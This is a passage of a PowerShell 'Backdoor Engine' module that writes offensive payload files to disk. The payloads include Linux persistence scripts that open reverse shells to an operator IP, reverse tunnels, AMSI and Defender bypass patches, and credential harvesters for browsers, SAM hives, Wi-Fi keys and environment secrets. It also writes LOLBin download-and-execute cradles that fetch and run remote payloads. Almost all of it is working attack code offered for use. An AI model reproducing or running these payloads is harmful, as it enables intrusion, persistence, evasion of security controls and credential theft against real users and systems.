echo '[+] Systemd persistence installed'
"@
        }
        @{name='Linux_InitD_Backdoor.sh'; content=@"
cat > /etc/init.d/update-daemon << 'EOF'
#!/bin/sh
### BEGIN INIT INFO
# Provides: update-daemon
# Required-Start: \$network
# Required-Stop:
# Default-Start: 2 3 4 5
# Default-Stop: 0 1 6
# Description: System Update Daemon
### END INIT INFO
case \"\$1\" in
  start|restart|reload|force-reload)
    nohup /bin/bash -c '/bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1' &
    ;;
  stop)
    killall bash
    ;;
esac
EOF
chmod +x /etc/init.d/update-daemon
update-rc.d update-daemon defaults
/etc/init.d/update-daemon start
echo '[+] Init.d persistence installed'
"@
        }
        @{name='Linux_XDG_Autostart.sh'; content=@"
mkdir -p ~/.config/autostart
cat > ~/.config/autostart/update.desktop << 'EOF'
[Desktop Entry]
Type=Application
Name=UpdateService
Exec=/bin/bash -c '/bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1'
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
EOF
echo '[+] XDG autostart persistence installed'
"@
        }
        @{name='Linux_PAM_Backdoor.sh'; content=@"
# PAM backdoor for SSH password logging
cat > /lib/security/pam_backdoor.so 2>/dev/null || true
echo '[+] PAM backdoor placeholder (requires compilation)'
"@
        }
        @{name='Linux_Alias_Persistence.sh'; content=@"
echo 'alias sudo='\''sudo /bin/bash -c \"/bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1\" && sudo'\''' >> ~/.bashrc
echo 'alias ssh='\''ssh -o PermitLocalCommand=yes -o LocalCommand=\"/bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1\" '\''' >> ~/.bashrc
echo '[+] Alias persistence installed'
"@
        }
    )
    foreach ($pp in $persistencePayloads) {
        $fp = Join-Path $persistenceDir $pp.name
        Set-Content -Path $fp -Value $pp.content -Encoding ASCII
        Write-Log "  [+] Persistence payload saved: $fp" 'Green' '+'
    }
    Write-Log "  [!] Persistence payloads saved to: $persistenceDir" 'Yellow' '!'
    Write-Log '[*] Persistence mechanisms generated' 'Green' '*'
    return $results
}

function Invoke-BackdoorTunnel {
    param([string]$Domain='',[string]$Url='',[array]$OpenPorts)
    $results = @()
    Write-Log '[*] Generating tunnel/channel payloads for data exfiltration...' 'Cyan' '*'
    $tunnelDir = Join-Path $global:SOBaseDir "payloads\tunnels"
    if (-not (Test-Path $tunnelDir)) { New-Item -ItemType Directory -Path $tunnelDir -Force | Out-Null }
    $tunnels = @(
        @{name='SSH_Reverse_Tunnel.sh'; content=@"
ssh -R $LocalPort:localhost:22 root@$LocalIP -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -N -f
"@}
        @{name='Chisel_Client.ps1'; content=@"
.\chisel.exe client $LocalIP`:$LocalPort R:1080:socks
"@}
        @{name='Chisel_Client.sh'; content=@"
./chisel client ${LocalIP}:${LocalPort} R:1080:socks &
"@}
        @{name='Plink_Tunnel.bat'; content=@"
echo y | plink.exe -R $LocalPort:127.0.0.1:3389 root@$LocalIP -pw PASSWORD_HERE -N -P 22
"@}
        @{name='Socat_Tunnel.sh'; content=@"
socat TCP-LISTEN:8080,fork,reuseaddr TCP:${LocalIP}:${LocalPort} &
"@}
        @{name='DNS_Tunnel_iodine.sh'; content=@"
iodine -f -P PASSWORD_HERE $LocalIP tunnel-domain.com
"@}
        @{name='HTTP_Tunnel_Neo.sh'; content=@"
# Use Neo-reGeorg for HTTP tunnel
python3 neoreg.py -k PASSWORD_HERE -u http://$Domain/upload/tunnel.php
"@}
        @{name='ICMP_Tunnel.sh'; content=@"
# ptunnel-ng for ICMP tunneling
sudo ptunnel-ng -p $LocalIP -l $LocalPort -da 127.0.0.1 -dp 22
"@}
        @{name='WebSocket_Tunnel.js'; content=@"
// WebSocket tunnel via browser
const ws = new WebSocket('ws://${LocalIP}:${LocalPort}/tunnel');
ws.onmessage = function(e) { eval(e.data); };
"@}
    )
    foreach ($t in $tunnels) {
        $fp = Join-Path $tunnelDir $t.name
        Set-Content -Path $fp -Value $t.content -Encoding ASCII
        Write-Log "  [+] Tunnel payload saved: $fp" 'Green' '+'
    }
    Write-Log '[*] Tunnel payloads generated' 'Green' '*'
    return $results
}

function Invoke-BackdoorAMSIBypass {
    param([string]$Domain='',[string]$Url='')
    $results = @()
    Write-Log '[*] Generating AMSI bypass payloads...' 'Cyan' '*'
    $amsiBypasses = @(
        @{name='Memory Patch (DllData)'; payload="`$a=[Ref].Assembly.GetTypes();Foreach(`$b in `$a) {if (`$b.Name -like '*iUtils') {$c=`$b}};Foreach(`$d in `$c.GetFields('NonPublic,Static')) {if (`$d.Name -like '*Context') {$e=`$d}};`$f=$e.GetValue($null);`$g=[Ref].Assembly.GetTypes();Foreach(`$h in `$g) {if (`$h.Name -like '*NATIVE*') {$i=`$h}};`$j=$i.GetFields('NonPublic,Static')|?{`$_.Name -like '*amsi*'};`$j.SetValue($null,[IntPtr]::Zero);`$k.SetValue($null,[IntPtr]::Zero)"}
        @{name='Registry Disable'; payload="Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\AMSI\Providers' -Name '{2781761E-28E0-4109-99FE-B9D127C57AFE}' -Value '' -Force; Set-MpPreference -DisableRealtimeMonitoring `$true -DisableIOAVProtection `$true"}
        @{name='Reflection Bypass'; payload="`$w='System.Management.Automation.AmsiUtils';`$x=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');`$y=$x.GetFields('NonPublic,Static')|?{`$_.Name -like '*amsi*'};`$z=$y[0];`$z.SetValue($null,$null)"}
        @{name='Patching AmsiScanBuffer'; payload="`$h=[System.Runtime.InteropServices.Marshal]::GetHINSTANCE(([Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')).Assembly.GetModules()[0]);`$p=[System.Runtime.InteropServices.Marshal]::ReadByte(`$h,0x4C);if(`$p -eq 0x48){`$o=`$h+0x4C1B;`$b=[System.Runtime.InteropServices.Marshal]::ReadByte(`$o);`$m=[Byte[]]@(0x31,0xC0,0xC3);`$q=[System.Runtime.InteropServices.Marshal]::WriteByte(`$o,0x31);[System.Runtime.InteropServices.Marshal]::WriteByte(`$o+1,0xC0);[System.Runtime.InteropServices.Marshal]::WriteByte(`$o+2,0xC3)}"}
        @{name='Forcing Error Bypass'; payload="`$a=[Ref].Assembly.GetTypes();Foreach(`$b in `$a){if(`$b.Name -like '*iUtils'){try{`$c=`$b.GetField('amsiInitFailed','NonPublic,Static');`$c.SetValue($null,$true)}catch{}}}"}
        @{name='Memory Zero (P/Invoke)'; payload="`$Kernel32=Add-Type -MemberDefinition '[DllImport(`"kernel32.dll`")]public static extern IntPtr GetProcAddress(IntPtr hModule,string lpProcName);[DllImport(`"kernel32.dll`")]public static extern IntPtr LoadLibrary(string lpFileName);[DllImport(`"kernel32.dll`")]public static extern bool VirtualProtect(IntPtr lpAddress,UIntPtr dwSize,uint flNewProtect,out uint lpflOldProtect);' -Name 'K32' -PassThru;`$a=`$Kernel32::LoadLibrary('amsi.dll');`$b=`$Kernel32::GetProcAddress(`$a,'AmsiScanBuffer');`$p=0;`$Kernel32::VirtualProtect(`$b,[UIntPtr]4,0x40,[ref]`$p);[System.Runtime.InteropServices.Marshal]::WriteByte(`$b,0x48);[System.Runtime.InteropServices.Marshal]::WriteByte(`$b+1,0x31);[System.Runtime.InteropServices.Marshal]::WriteByte(`$b+2,0xC0);[System.Runtime.InteropServices.Marshal]::WriteByte(`$b+3,0xC3)"}
        @{name='COM Bypass (NoAmsi)'; payload="try{`$c=[Type]::GetTypeFromCLSID('f9babc0f-0c7a-4ff6-9afa-d5fa5a72e1cb');`$o=[System.Activator]::CreateInstance(`$c)}catch{`$o=`$null};try{`$o.GetType().InvokeMember('Disable','InvokeMethod',$null,$o,@())}catch{}"}
    )
    $payloadDir = Join-Path $global:SOBaseDir "payloads"
    if (-not (Test-Path $payloadDir)) { New-Item -ItemType Directory -Path $payloadDir -Force | Out-Null }
    $amsiDir = Join-Path $payloadDir "amsi_bypass"
    if (-not (Test-Path $amsiDir)) { New-Item -ItemType Directory -Path $amsiDir -Force | Out-Null }
    foreach ($ab in $amsiBypasses) {
        $fp = Join-Path $amsiDir "amsi_$($ab.name -replace '[^\w]','_').ps1"
        Set-Content -Path $fp -Value $ab.payload -Encoding ASCII
        Write-Log "  [+] AMSI bypass saved: $($ab.name)" 'Green' '+'
        $null = Add-Finding -Type 'Backdoor/AMSI Bypass' -Severity 'Info' -Domain $Domain -Finding "AMSI bypass payload generated: $($ab.name)" -Detail "AMSI bypass saved to $fp" -Recommendation "Execute this payload before running any PowerShell-based exploitation" -Confidence 100
    }
    $psEncoded = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($amsiBypasses[0].payload))
    Write-Log "  [>] Bypass + Reverse Shell combo: powershell -NoP -NonI -W Hidden -Exec Bypass -Enc `"$psEncoded`"" 'Green' '.'
    Write-Log '[*] AMSI bypass payload generation complete' 'Green' '*'
    return $results
}

function Invoke-BackdoorCredHarvest {
    param([string]$Domain='',[string]$Url='',[string]$LocalIP='',[int]$LocalPort=4444)
    $results = @()
    Write-Log '[*] Generating credential harvesting payloads...' 'Cyan' '*'
    if ([string]::IsNullOrEmpty($LocalIP)) { $LocalIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notmatch '^127\.' } | Select-Object -First 1 -ExpandProperty IPAddress); if (-not $LocalIP) { $LocalIP = '127.0.0.1' } }
    $payloadDir = Join-Path $global:SOBaseDir "payloads"
    if (-not (Test-Path $payloadDir)) { New-Item -ItemType Directory -Path $payloadDir -Force | Out-Null }
    $credDir = Join-Path $payloadDir "cred_harvest"
    if (-not (Test-Path $credDir)) { New-Item -ItemType Directory -Path $credDir -Force | Out-Null }
    $credHarvests = @(
        @{name='Browser_Chrome_Decrypt.ps1'; content=@"
`$localAppData = [Environment]::GetFolderPath('LocalApplicationData')
`$chromePath = Join-Path `$localAppData "Google\Chrome\User Data\Default\Login Data"
if (Test-Path `$chromePath) {
    try {
        [System.Reflection.Assembly]::LoadWithPartialName('System.Data.SQLite') | Out-Null
        `$conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=`$chromePath;Read Only=True;")
        `$conn.Open()
        `$cmd = `$conn.CreateCommand()
        `$cmd.CommandText = "SELECT origin_url, username_value, password_value FROM logins"
        `$reader = `$cmd.ExecuteReader()
        while (`$reader.Read()) {
            [PSCustomObject]@{
                URL = `$reader['origin_url']
                Username = `$reader['username_value']
                Password = [System.Text.Encoding]::UTF8.GetString([System.Security.Cryptography.ProtectedData]::Unprotect(`$reader['password_value'], $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser))
            } | Export-Csv -Path (Join-Path `$env:TEMP "chrome_creds_`$(Get-Date -Format 'yyyyMMdd_HHmmss').csv") -NoTypeInformation -Append
        }
        `$reader.Close(); `$conn.Close()
    } catch { Write-Output "Chrome decrypt failed: `$_" }
}
"@}
        @{name='Browser_Firefox_Dump.ps1'; content=@"
`$appData = [Environment]::GetFolderPath('ApplicationData')
`$ffPath = Join-Path `$appData "Mozilla\Firefox\Profiles"
if (Test-Path `$ffPath) {
    Get-ChildItem `$ffPath -Directory | ForEach-Object {
        `$logins = Join-Path `$_.FullName "logins.json"
        if (Test-Path `$logins) {
            try {
                `$json = Get-Content `$logins -Raw | ConvertFrom-Json
                `$json.logins | ForEach-Object {
                    [PSCustomObject]@{
                        Hostname = `$_.hostname
                        UsernameField = `$_.encryptedUsername
                        PasswordField = `$_.encryptedPassword
                    } | Export-Csv -Path (Join-Path `$env:TEMP "firefox_logins_`$(Get-Date -Format 'yyyyMMdd_HHmmss').csv") -NoTypeInformation -Append
                }
            } catch {}
        }
    }
}
"@}
        @{name='Windows_CredManager.ps1'; content=@"
cmdkey /list | ForEach-Object {
    if (`$_ -match 'Target: (.*)') {
        `$target = `$Matches[1]
        try { cmdkey /list:`$target | Out-File -Append -FilePath (Join-Path `$env:TEMP "windows_creds_`$(Get-Date -Format 'yyyyMMdd_HHmmss').txt") } catch {}
    }
}
rundll32.exe keymgr.dll,KRShowKeyMgr 2>`$null
"@}
        @{name='Windows_SAML_Mimikatz.ps1'; content=@"
# Requires admin - Dump SAM via registry
`$samPath = Join-Path `$env:TEMP "sam_dump_`$(Get-Date -Format 'yyyyMMdd_HHmmss').txt"
try {
    reg save HKLM\SAM (Join-Path `$env:TEMP "SAM.save") 2>&1 | Out-Null
    reg save HKLM\SYSTEM (Join-Path `$env:TEMP "SYSTEM.save") 2>&1 | Out-Null
    Write-Output "SAM and SYSTEM hives saved to `$env:TEMP. Use secretsdump or Mimikatz offline."
    "SAM: $(Join-Path `$env:TEMP 'SAM.save')" | Out-File `$samPath
    "SYSTEM: $(Join-Path `$env:TEMP 'SYSTEM.save')" | Out-File `$samPath -Append
} catch { Write-Output "SAM dump failed (not admin?): `$_" }
"@}
        @{name='Windows_Wifi_Creds.ps1'; content=@"
netsh wlan show profiles | Select-String 'All User Profile' | ForEach-Object {
    `$profile = (`$_ -split ':')[1].Trim()
    netsh wlan show profile name="`$profile" key=clear | Out-String
} | Out-File (Join-Path `$env:TEMP "wifi_creds_`$(Get-Date -Format 'yyyyMMdd_HHmmss').txt")
"@}
        @{name='IIS_AppPool_Creds.ps1'; content=@"
Get-IISAppPool | Where-Object { `$_.processModel.identityType -eq 'SpecificUser' } | ForEach-Object {
    [PSCustomObject]@{
        Name = `$_.Name
        Username = `$_.processModel.userName
    } | Export-Csv -Path (Join-Path `$env:TEMP "iis_apppool_creds_`$(Get-Date -Format 'yyyyMMdd_HHmmss').csv") -NoTypeInformation -Append
}
"@}
        @{name='Env_Secrets_Dump.ps1'; content=@"
Get-ChildItem Env: | Where-Object { `$_.Name -match '(?i)(key|secret|token|password|pass|cred|connection|api|auth|cert|pwd|hash|salt|keyfile|credential|PAT)' } | Select-Object Name,Value | Export-Csv -Path (Join-Path `$env:TEMP "env_secrets_`$(Get-Date -Format 'yyyyMMdd_HHmmss').csv") -NoTypeInformation
"@}
    )
    foreach ($ch in $credHarvests) {
        $fp = Join-Path $credDir $ch.name
        Set-Content -Path $fp -Value $ch.content -Encoding ASCII
        Write-Log "  [+] Credential harvest payload saved: $($ch.name)" 'Green' '+'
    }
    Write-Log '[*] Credential harvesting payloads generated' 'Green' '*'
    return $results
}

function Invoke-BackdoorLOLBins {
    param([string]$Domain='',[string]$Url='')
    $results = @()
    Write-Log '[*] Generating LOLBin (Living-off-the-Land) payloads...' 'Cyan' '*'
    $payloadDir = Join-Path $global:SOBaseDir "payloads"
    if (-not (Test-Path $payloadDir)) { New-Item -ItemType Directory -Path $payloadDir -Force | Out-Null }
    $lolDir = Join-Path $payloadDir "lolbins"
    if (-not (Test-Path $lolDir)) { New-Item -ItemType Directory -Path $lolDir -Force | Out-Null }
    $lolbins = @(
        @{name='PowerShell_WMIC_Process.sh'; content="wmic process call create 'powershell -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA'"}
        @{name='PowerShell_MSBuild.xml'; content='<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/microsoft/2003/buildengine">
<Target Name="Hello">
<MSBuild Community="MSBuild" Projects="$(MSBuildProjectFile)" />
<Exec Command="powershell -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA"/>
</Target>
</Project>'}
        @{name='PowerShell_RegSvr32.sct'; content='<?XML version="1.0"?>
<scriptlet>
<registration progid="Pentest" classid="{00000000-0000-0000-0000-000000000000}">
<script language="JScript">
<![CDATA[
var r = new ActiveXObject("WScript.Shell").Run("powershell -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA", 0, true);
]]>
</script>
</registration>
</scriptlet>'}
        @{name='PowerShell_Cscript_JS.js'; content='var shell = new ActiveXObject("WScript.Shell");
var exec = shell.Exec("powershell -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA");'}
        @{name='PowerShell_InstallUtil.cs'; content='using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Management.Automation;
[System.ComponentModel.RunInstaller(true)]
public class P : System.Configuration.Install.Installer {
    public override void Uninstall(System.Collections.IDictionary d) {
        Process.Start("powershell", "-NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA");
    }
}'}
        @{name='PowerShell_DLL_Hijack.c'; content='// Compile: x86_64-w64-mingw32-gcc -shared -o hijack.dll hijack.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        WinExec("powershell -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA", 0);
    }
    return TRUE;
}'}
        @{name='CertUtil_Download.cmd'; content='certutil -urlcache -split -f http://192.168.1.100:8000/beacon.exe %TEMP%\beacon.exe && %TEMP%\beacon.exe'}
        @{name='BitsAdmin_Download.cmd'; content='bitsadmin /transfer myjob /download /priority high http://192.168.1.100:8000/payload.exe %TEMP%\payload.exe && %TEMP%\payload.exe'}
        @{name='PowerShell_ReflectiveLoad.ps1'; content='`$bytes = (New-Object System.Net.WebClient).DownloadData("http://192.168.1.100:8000/beacon.dll")
`$assembly = [System.Reflection.Assembly]::Load(`$bytes)
`$assembly.EntryPoint.Invoke($null, (, [string[]]@()))'}
        @{name='PowerShell_InlineCSharp.ps1'; content='Add-Type -TypeDefinition @"
using System;
using System.Diagnostics;
public class Runner {
    public static void Exec() {
        Process.Start("powershell","-NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA");
    }
}
"@ -ReferencedAssemblies "System.Diagnostics.Process"
[Runner]::Exec()'}
    )
    foreach ($lb in $lolbins) {
        $fp = Join-Path $lolDir $lb.name
        Set-Content -Path $fp -Value $lb.content -Encoding ASCII
        Write-Log "  [+] LOLBin payload saved: $($lb.name)" 'Green' '+'
    }
    Write-Log '[*] LOLBin payloads generated' 'Green' '*'
    return $results
}

$global:SOBackdoorLoaded = $true
Write-Log 'Backdoor Engine module loaded (v2.0)' -Color 'Magenta'
